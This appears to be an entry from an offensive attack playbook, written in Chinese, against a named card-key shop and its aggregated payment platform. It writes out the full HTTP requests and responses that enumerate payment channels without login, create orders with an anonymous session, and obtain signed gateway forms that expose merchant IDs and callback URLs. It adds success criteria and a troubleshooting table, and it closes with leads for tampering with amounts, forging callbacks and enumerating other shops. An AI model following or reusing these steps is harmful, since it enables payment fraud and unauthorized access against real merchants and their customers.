# 卡密店铺 + 聚合支付链路全免登录（通道枚举 → 建单 → 网关签名报文）

## 与条目 #547 的关系
`#547`（shopapi-shop-unauth-goods-price-enum）覆盖同一 shopApi 后端的**商品/定价/配置**免鉴权。
本条目是它的**下一段链路**：收款的通道枚举 + 聚合平台免登录建单 + 下游网关真实签名报文。
两者共用同一个前置（公开店铺 slug），但不重复。打同族站先走 #547 摸商品，再按本条目走支付面。

## 定性
- 店铺侧 `POST /shopApi/Shop/getUserChannel`：身份仍只是请求体 `token`（= 公开 slug），无 Cookie/登录校验，直接吐收款通道与下游类型。
- 支付侧 `pay.<domain>/user/testpay/init` + `/user/testpay/submit`：只要求一个**匿名自取**的 PHPSESSID + 同单 csrf_token，无需任何账号即可在聚合平台上建真实订单。
- 服务端会用平台密钥对订单签名并返回下游网关（易支付 `submit.php`）表单，`pid` / `sign` / `sign_type=MD5` / `notify_url` / `return_url` 全量可见。
→ 结果为：通道归属、平台 pid、签名生成结果、回调地址结构全部对未登录者开放。

## 前置
- 已知公开店铺 slug：打开任意商品页，取 `/shop/<slug>` 路径段（本例 `NYnb`，公开值，无需爆破）
- 无账号、无 Cookie（PHPSESSID 由自己取）、无需特殊 UA
- POST 一律 `Content-Type: application/json`
- 直连：`curl --noproxy '*'`（平台出口代理会污染 POST 响应）

## 步骤 1：收款通道枚举 + 下游类型判定
```
POST /shopApi/Shop/getUserChannel HTTP/1.1
Host: shop.luofk.com
Content-Type: application/json

{"token":"NYnb"}
```
响应（200）：
```
{"code":1,"data":[{"id":7,"name":"支付宝","code":"Yipay"},{"id":8,"name":"微信","code":"Yipay"}]}
```
`code=Yipay` 即下游为「易支付」系聚合网关，说明后续 submit 表单里的 `pid` 是易支付商户号，
可据此套用易支付回调/验签类打法。`id` 为平台内部通道 id。

## 步骤 2：取匿名会话并建单
```
GET https://pay.luofk.com/            # 只为拿 PHPSESSID，写进 jar
POST https://pay.luofk.com/user/testpay/init HTTP/1.1
Host: pay.luofk.com
Cookie: PHPSESSID=<jar>
Content-Type: application/json

{}
```
响应（200）：
```
{"code":200,"data":{"csrf_token":"7d0e...","trade_no":"2026110403215284950","paytype":[{"name":"wxpay"}]}}
```
`trade_no`（长数字串）+ `csrf_token` 必须成对取自**同一次** init 响应。

## 步骤 3：submit 取真实网关签名报文
```
POST https://pay.luofk.com/user/testpay/submit HTTP/1.1
Host: pay.luofk.com
Cookie: PHPSESSID=<jar>
Content-Type: application/json

{"csrf_token":"7d0e...","trade_no":"2026110403215284950"}
```
响应（200，HTML 支付页）核心片段：
```html
<form id="dopay" action="https://wfkaw.luofk.com/submit.php" method="post">
  pid=1003
  type=wxpay
  money=0.01
  out_trade_no=2026110403215284950
  sign=12307efeb782bcd6a01b910e4e7ed2db
  sign_type=MD5
  notify_url=https://pay.luofk.com/pay/notify/2026110403215284950/
  return_url=.../pay/return/
</form>
```
拿到 `sign` 就证明平台已用密钥为本单签名，同时暴露了 `pid=1003` 归属与回调 URL 结构。

## 判据（全部满足才算成立）
1. `getUserChannel` 无 Cookie → 200 + `code=1` + 含 `code`/`name` 的数组；
2. `testpay/init` 仅持自取 PHPSESSID → 200 + `code=200` + `csrf_token` + `trade_no`；
3. `testpay/submit` → 200 且响应中出现 `submit.php` 表单与 `sign=`、`sign_type=MD5`、`pid=`。

## 阴性对照
- 去掉 `token` 或换错 slug → `code!=1` / 空数组，说明 slug 仍是唯一身份而非全开。
- 清空 jar 直接打 submit → 失败，说明卡点在「匿名会话 + 同单 csrf」而非完全无状态。
- `trade_no` 与 `csrf_token` 交叉搭配（不同单）→ 失败，可用来确认两者绑定关系。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 405 | 打了 GET；`getUserChannel`/`init`/`submit` 全是 POST |
| 400 / JSON 解析错 | 缺 `Content-Type: application/json` 或 body 非法 |
| `code!=1` | token 填了店铺名/数字 id，应填 `/shop/<slug>` 的 slug |
| init 返回 code!=200 | 没先 GET 首页拿 PHPSESSID，或复用了过期 jar |
| submit 失败 | `csrf_token`/`trade_no` 不同单，或跨会话复用 |
| 支付页 `type` 与通道 `code` 不一致 | 正常：paytype 是演示固定值（wxpay），通道 code 是下游标识（Yipay），不要据此判失败 |
| 404 | 接口前缀随部署变化，先从首页 bundle grep `testpay` / `shopApi` 确认真实路径 |

## 展示/利用边界（本条目内已实测到的部分）
- 已验证：免登录建单 + 拿到真实 sign。
- 未在本条目内闭环、可续打的方向：拿到的 `sign` 直接 POST 到 `submit.php` 走完支付页；
  改 `money`/`out_trade_no` 做金额与订单篡改；以 `pid=1003` + 回调 URL 结构套易支付回调伪造打法
  （参考 #240/#241/#231）；换 slug 枚举同族的其它店铺与通道（IDOR 横向）。